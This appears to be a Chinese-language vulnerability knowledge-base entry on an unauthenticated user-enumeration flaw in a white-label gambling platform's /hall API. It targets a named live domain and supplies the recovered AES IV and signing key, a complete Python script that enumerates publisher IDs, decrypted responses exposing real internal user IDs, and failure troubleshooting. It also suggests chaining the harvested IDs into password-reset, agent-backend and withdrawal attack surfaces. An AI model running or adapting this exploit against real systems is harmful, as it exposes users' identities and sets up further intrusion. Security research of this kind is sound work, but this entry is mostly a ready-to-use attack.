# 白标博彩 SaaS /hall 大厅 publicityPlaza/publisher 未授权跨用户身份枚举

## 0. 原理与前提
- `/hall` 网关（pig4cloud 白标博彩 SaaS，多租户 siteCode）对 `message` 命名空间下的只读接口
  `/hall/api/message/publicityPlaza/publisher` **只校验请求能否解包，不校验调用者身份**。
- 该接口是「晒单/发现广场」的资料卡：入参 `publisher`（自增主键），返回该发布者的
  `id / useridx（平台内部数字用户ID）/ nickname / avatar / certName / articlesCount`。
- 因此它是**未认证的跨用户枚举 oracle**：publisherId 自增，逐个请求即可把 `昵称 → 内部 useridx` 建库。
- 不返回账号、手机、邮箱、余额；`data`（文章列表）对匿名恒为空 → 影响面为身份/资料面，定级 low。
- 前提：只需能访问大厅 API 域名 + 知道租户 siteCode + 一个 enabled 币种 + 前端公开的游客静态 token。

## 1. 协议要素（te 容器，见 kb id=1324 完整还原）
```
IV           = 5421698523412578
SK(签名key)  = tgJt2ol!^E)E8(%P          # 前端 chunk 运行时 getSK()
请求体 key    = md5(token + md5(token))[2:18]
请求体        = AES-128-CBC + ZeroPadding + base64 -> {"encryptString": "<b64>"}
响应          = 同样 key 解
sign 头       = b64(AES_CBC(SK, IV).encrypt(serverTime + x-request-id))
```
必需请求头：`Token` / `Sitecode` / `Currency` / `Language` / `Platformtype: 5` /
`X-Data-Mode: json_cipher` / `X-Request-Id` / `X-Version` / `Sign` / `Content-Type: application/json`。
（`x-version` 取首页 bundle 里的实际值；缺 `x-version`+`x-request-id` 会落到 13 字节 403 头级规则。）

## 2. 复现脚本
```python
#!/usr/bin/env python3
# pip install pycryptodome requests
import base64, hashlib, json, sys, time, uuid
import requests
from Crypto.Cipher import AES

BASE  = sys.argv[1] if len(sys.argv) > 1 else "https://www.jxgj.one"
TOKEN = sys.argv[2] if len(sys.argv) > 2 else "<大厅前端 SPA 内联的公开游客静态 token>"
SITE  = sys.argv[3] if len(sys.argv) > 3 else "1366"
CUR   = sys.argv[4] if len(sys.argv) > 4 else "USDT"

IV = b"5421698523412578"
SK = b"tgJt2ol!^E)E8(%P"

def aes_key(tok: str) -> bytes:
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def pad(b: bytes) -> bytes:
    return b + b"\x00" * (-len(b) % 16)

def enc(tok: str, obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(aes_key(tok), AES.MODE_CBC, IV).encrypt(pad(raw))).decode()

def dec(tok: str, b64: str) -> str:
    pt = AES.new(aes_key(tok), AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    return pt.rstrip(b"\x00").decode(errors="replace")

def sign_hdr():
    rid = str(uuid.uuid4())
    ts  = str(int(time.time() * 1000))
    sg  = base64.b64encode(AES.new(SK, AES.MODE_CBC, IV).encrypt(pad((ts + rid).encode()))).decode()
    return rid, ts, sg

def call(path: str, obj):
    rid, ts, sg = sign_hdr()
    h = {
        "Token": TOKEN, "Sitecode": SITE, "Currency": CUR, "Language": "zh",
        "Platformtype": "5", "X-Data-Mode": "json_cipher",
        "X-Request-Id": rid, "Timestamp": ts, "X-Version": "<bundle 实际值>",
        "Sign": sg, "Content-Type": "application/json",
    }
    r = requests.post(BASE + path, headers=h,
                      data=json.dumps({"encryptString": enc(TOKEN, obj)}), timeout=20)
    txt = r.text.strip()
    try:
        j = json.loads(txt)
        if isinstance(j, dict) and "encryptString" in j:   # 响应包一层信封
            txt = j["encryptString"]
        else:
            return j
    except Exception:
        pass
    return json.loads(dec(TOKEN, txt))

if __name__ == "__main__":
    PATH = "/hall/api/message/publicityPlaza/publisher"
    for pid in [1, 3, 5, 2, 10, 100, 1000]:     # 前三为真实 id，后四为负控
        d = call(PATH, {"publisher": pid, "page": 1, "size": 5})
        p = (d.get("data") or {}).get("publisher") or {}
        print(f'publisher={pid:<5} code={d.get("code")} id={p.get("id")} '
              f'useridx={p.get("useridx")} nickname={p.get("nickname")!r}')
        time.sleep(1.2)                          # 控制速率，>=1s
```

## 3. 实测记录（siteCode=1366，2026-11-12）
```
POST /hall/api/message/publicityPlaza/publisher HTTP/1.1
Host: www.jxgj.one
Token: <前端公开游客静态 token>
Sitecode: 1366
Currency: USDT
X-Data-Mode: json_cipher
Content-Type: application/json

{"encryptString":"<AES({\"publisher\":1,\"page\":1,\"size\":5})>"}
```
响应（解密后）：
```json
{"code":1,"msg":"返回成功","data":{"publisher":{"id":1,"useridx":324786512,
 "nickname":"<三字中文昵称>","avatar":"{$WG_BUCKET_SITE$}/siteadmin/default/2D/img_txn20.png",
 "articlesCount":0,"certIcon":"","certName":""},"data":[]}}
```
| publisher | 结果 |
|---|---|
| 1 | id=1, useridx=324786512, 真实昵称 |
| 3 | id=3, useridx=979331218, 真实昵称 |
| 5 | id=5, useridx=328177556, 真实昵称 |
| 2 / 10 / 100 / 1000 | `{"id":0,"useridx":0,"nickname":""}` 空结构（负控） |
| 入参改名 useridx / userIdx / id / publisherId / publisherID | 同样回 id=0（证明真实入参名 = `publisher`） |

## 4. 判据
1. `code=1` 且 `data.publisher.id == 请求的 publisher`、`useridx != 0`、`nickname` 非空 → 用户存在，
   泄漏 `nickname + avatar + 内部 useridx + certName`。
2. 不存在/非法 id → 固定空结构（`id=0,useridx=0,nickname=""`），与命中项可明确二分 → 是 oracle 不是回显。
3. 必须做负控：只回 id=0 才说明该 id 不存在；要同时确认 id=1/3/5 等能拿到不同真实数据。

## 5. 常见失败原因
| 现象 | 原因 |
|---|---|
| `{"code":999,"msg":"解析包异常"}` | `Token` 头为空（本接口不接受无 token） |
| `{"err_code":410099,"msg":"The current device has been logged out..."}` | 打到了 api_domain 网关而不是大厅 API 域名，或 token 失效 |
| HTTP 403 且 body 仅 13 字节 | 缺 `x-version` / `x-request-id` 头，被头级规则拒 |
| 解密 padding error / 乱码 | token 与加密时用的 token 不一致（token 同时决定请求体密钥） |
| `code` 非 1、msg 提示缺少参数 | 入参名写错：只认 `publisher`，`publisherId/useridx/id` 一律 id=0 |
| 全部 id 都回空结构 | siteCode/币种不对（租户关闭了该币种），或该租户未开 Plaza 模块 |

## 6. 扩面与关联
- publisherId 为自增主键，可 1..N 线性枚举；建议 1 req/s 并跳过 id=0 终点。
- 拿到 `useridx` 后可回填到「按 useridx 定位」的攻击面：代理后台 promote/agent 接口、
  找回密码/验证码接口、财务/提现路由等（见同栈其它 kb 条目）。
- 同命名空间组合：`postArticle` 匿名发帖（kb id=1372）→ 发帖拿到 publisher id → 本接口读作者资料。
- 协议/密钥还原：kb id=1324；快照/签名密钥：kb id=1336。

## 7. 边界（别夸大）
仅泄漏展示字段。未返回账号、手机、邮箱、余额、投注记录；`data`（文章列表）匿名恒空。
不要把本条当账号接管或资金面漏洞上报。